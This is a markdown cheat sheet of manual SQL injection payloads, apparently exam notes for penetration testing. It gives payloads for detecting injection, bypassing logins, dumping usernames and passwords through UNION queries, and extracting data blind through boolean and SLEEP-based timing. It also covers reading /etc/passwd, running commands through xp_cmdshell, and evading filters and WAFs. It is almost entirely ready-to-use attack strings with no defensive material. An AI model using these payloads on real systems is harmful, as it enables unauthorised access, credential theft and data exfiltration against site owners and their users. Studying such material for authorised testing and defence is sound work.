# SQL Injection — Manual Cheat Sheet

> Automated tool: [sqlmap](sqlmap.md). Per-DBMS payloads:
> [PayloadsAllTheThings/SQL Injection](../references/PayloadsAllTheThings/SQL%20Injection/).
> This sheet = the manual payloads to try by hand in an exam.

## 1. Detect it

Inject these into a parameter and watch for errors / changed behaviour:
```
'                     ← a lone quote often triggers a SQL error
"
`
')
;
--                    ← comment
' OR '1'='1
' AND '1'='2          ← false → page changes = injectable
1'                    ← numeric context
```
**Error-based detection:** a MySQL/SQL syntax error in the response = strong signal.

## 2. Authentication bypass (login forms)

Put in the **username** (and/or password) field:
```sql
' OR '1'='1
' OR '1'='1'-- -
' OR 1=1-- -
admin'-- -
admin'#
' OR '1'='1' LIMIT 1-- -
") OR ("1"="1
```
`admin'-- -` logs in as `admin` by commenting out the password check.

## 3. Comment syntax (end the query / kill the rest)

| DBMS | Comments |
|------|----------|
| MySQL | `-- -` (needs space/`-` after), `#`, `/* */` |
| PostgreSQL | `-- `, `/* */` |
| MSSQL | `-- `, `/* */` |
| Oracle | `-- `, `/* */` |
| SQLite | `-- `, `/* */` |

> Always use `-- -` (dash-dash-space-dash) — safest form in URLs.

## 4. UNION-based (pull data into the page)

**Step 1 — find the number of columns:**
```sql
' ORDER BY 1-- -      ← increment until it errors; last working number = column count
' ORDER BY 2-- -
...
' UNION SELECT NULL-- -            ← or: add NULLs until no error
' UNION SELECT NULL,NULL-- -
```
**Step 2 — find which columns print** (put markers):
```sql
' UNION SELECT 1,2,3-- -           ← see which numbers appear on the page
```
**Step 3 — extract data** into the visible columns:
```sql
' UNION SELECT 1,database(),version()-- -
' UNION SELECT 1,table_name,3 FROM information_schema.tables-- -
' UNION SELECT 1,column_name,3 FROM information_schema.columns WHERE table_name='users'-- -
' UNION SELECT 1,concat(username,0x3a,password),3 FROM users-- -
```
`0x3a` = `:`. Use `concat()` / `group_concat()` to merge multiple columns into one.

## 5. Useful queries per DBMS

**MySQL**
```sql
SELECT version();  SELECT database();  SELECT user();
SELECT table_name FROM information_schema.tables WHERE table_schema=database();
SELECT column_name FROM information_schema.columns WHERE table_name='users';
SELECT group_concat(user,0x3a,password) FROM users;
SELECT load_file('/etc/passwd');          -- file read (needs FILE priv)
```
**PostgreSQL**
```sql
SELECT version();  SELECT current_database();
SELECT string_agg(table_name,',') FROM information_schema.tables;
```
**MSSQL**
```sql
SELECT @@version;  SELECT db_name();
SELECT name FROM sysobjects WHERE xtype='U';   -- tables
EXEC xp_cmdshell 'whoami';                      -- command exec if enabled!
```
**Oracle** (needs `FROM dual`, no `LIMIT`)
```sql
SELECT banner FROM v$version;
SELECT table_name FROM all_tables;
' UNION SELECT NULL FROM dual-- -
```
**SQLite**
```sql
SELECT sqlite_version();
SELECT name FROM sqlite_master WHERE type='table';
SELECT sql FROM sqlite_master;    -- see table definitions
```

## 6. Blind SQLi (no data/errors shown)

**Boolean-based** — page differs on true vs false:
```sql
' AND 1=1-- -        ← page normal
' AND 1=2-- -        ← page different → blind injection confirmed
' AND substring(database(),1,1)='a'-- -   ← extract char by char
' AND (SELECT count(*) FROM users)>0-- -
```
**Time-based** — nothing differs, so make it sleep on true:
```sql
MySQL:  ' AND SLEEP(5)-- -
        ' AND IF(1=1,SLEEP(5),0)-- -
        ' AND IF(substring(user(),1,1)='r',SLEEP(5),0)-- -
MSSQL:  '; WAITFOR DELAY '0:0:5'-- -
Postgres: ' AND 1=(SELECT 1 FROM pg_sleep(5))-- -
Oracle: ' AND 1=(dbms_pipe.receive_message('a',5))-- -
```

## 7. WAF / filter bypasses
- Case: `UnIoN SeLeCt`
- Inline comments: `UN/**/ION SE/**/LECT`
- Spaces → `/**/`, `%09` (tab), `%0a`, `+`, `()`
- `OR`/`AND` filtered → `||` / `&&`, or `' OR(1)=(1)`
- Quotes filtered → use hex: `0x61646d696e` instead of `'admin'`, or `char(97,...)`
- Double-encode, or swap `=` for `LIKE` / `IN`

## 8. Exam checklist
- [ ] Break the query: `'`, `"`, `)`, numeric `1`.
- [ ] Login box? → `admin'-- -` and `' OR '1'='1'-- -`.
- [ ] Data visible on page? → `ORDER BY` to count cols → `UNION SELECT` to dump.
- [ ] No output but page changes? → boolean blind. No change at all? → time blind (`SLEEP`).
- [ ] Identify DBMS (`version()` / `@@version`) → use its table/column queries.
- [ ] Stuck by hand? → [sqlmap](sqlmap.md) with `-p <param>`.
